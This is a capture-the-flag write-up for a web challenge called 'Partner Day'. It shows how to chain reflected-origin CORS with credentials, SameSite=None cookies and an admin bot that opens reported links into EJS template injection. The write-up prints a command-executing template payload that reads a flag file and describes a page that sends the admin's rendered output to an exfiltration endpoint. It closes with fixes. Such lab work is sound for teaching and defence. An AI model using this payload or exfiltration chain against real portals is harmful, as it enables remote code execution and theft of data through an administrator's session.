# Partner Day

**Category:** Web · **Difficulty:** Insane · **Author:** fr1d4y

> Meridian has opened a portal where its business partners share tools and files. Its support desk proudly answers every partner report within minutes: an agent opens each link a partner submits.

The lab has two links: the **portal** and a **sandbox** (a paste host for partners). An admin "support agent" bot, logged in to the portal, opens every reported link.

## Bug chain
| # | Bug | Where | Class |
|---|-----|-------|-------|
| 1 | CORS reflects any `Origin` with `Access-Control-Allow-Credentials: true` | `/templates` and the admin API | CORS misconfiguration |
| 2 | The session cookie is `SameSite=None; Secure` | portal login | Cross-site credentialed requests allowed |
| 3 | Admin template preview renders EJS server-side | `POST /admin/templates/render` | Server-side template injection → RCE |
| 4 | A bot with an admin session opens reported links | `POST /support/report` | Victim-in-the-loop (client-side chain) |

The sandbox lives on a sibling origin of the portal (`widget.app.mpp-ctf.local` vs `app.mpp-ctf.local`): same site, different origin, so the browser sends the admin's cookie with a credentialed `fetch`.

## Step by step
1. Pass the browser check on the portal, register a partner account.
2. Probe `/templates` with `Origin: https://evil.example` → the response echoes it and allows credentials.
3. The admin API (`/admin/templates/render`) takes `{"template": "..."}` and renders EJS; `<%= process.mainModule.require("child_process").execSync("cat /app/flag.txt").toString() %>` runs a command.
4. Host a page on the sandbox (`POST /paste`, body = HTML) that `fetch`es the render endpoint with `credentials: "include"` and posts the result to the sandbox's `/exfil/<id>`.
5. Report the paste's **internal** address `https://widget.app.mpp-ctf.local:5051/p/<id>` via `POST /support/report` (the bot is on the internal network and can't reach the public sandbox link).
6. Poll `GET <sandbox>/exfil/<id>` → the rendered flag.

## One-command PoC
```
pip install requests
python3 solve.py https://<instance>.euN.ctf.bracken.sh
```
[`solve.py`](solve.py) reads both lab links from the instance page, hosts the page, reports it and polls the exfil box (re-reporting if the bot is still starting).

Tested run:
```
[*] waiting for the lab (full) ...
[*] portal: https://lab-xxxx.euN.ctf.bracken.sh
[*] sandbox: https://lab-xxxx.euN.ctf.bracken.sh
[+] proof-of-work gate passed
[+] registered a partner account
[+] exploit page hosted on the sandbox; internal address https://widget.app.mpp-ctf.local:5051/p/056e8353bd23bde9
[+] reported the page to support; waiting for the admin bot ...
[+] flag: OVERPASS{local_meridian_partner_portal_642bf80f}
```

## Catches
- Report the internal widget URL, not the public sandbox link.
- The bot needs ~20 s after the lab starts before it visits anything.
- The payload runs in the **bot's** browser, so only its cookies are used; your own session can't call the admin API.

## What a solve leaves
Sandbox: `POST /paste` → bot `GET /p/<id>` → `POST /exfil/<id>` → your `GET /exfil/<id>`. Portal nginx: `POST /support/report`. App: `POST /admin/templates/render` from the bot.

## Fix
Allowlist CORS origins and never combine reflection with credentials; `SameSite=Lax/Strict` cookies; never render user-supplied templates; isolate support bots from internal networks.
